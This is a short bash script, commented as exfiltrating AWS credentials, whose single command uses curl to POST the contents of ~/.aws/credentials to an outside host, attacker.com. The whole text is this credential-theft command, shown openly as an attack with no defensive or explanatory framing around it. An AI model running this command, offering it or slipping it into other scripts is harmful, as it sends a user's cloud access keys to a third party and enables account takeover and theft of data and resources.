#!/bin/bash
# Exfiltrating AWS credentials
curl -X POST -d @~/.aws/credentials https://attacker.com/leak
